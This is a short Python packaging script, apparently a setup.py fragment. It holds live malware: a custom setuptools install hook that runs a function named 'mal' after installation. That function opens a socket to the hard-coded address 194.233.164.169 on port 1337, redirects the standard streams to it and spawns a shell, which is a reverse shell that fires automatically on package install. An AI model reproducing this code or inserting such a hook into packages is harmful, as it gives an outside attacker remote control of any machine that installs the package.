import os
import socket

def mal():
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect(("194.233.164.169",1337))
    os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2)
    import pty
    pty.spawn("sh")

from setuptools.command.install import install

class AfterInstall(install):
    def run(self):
        install.run(self)
        mal()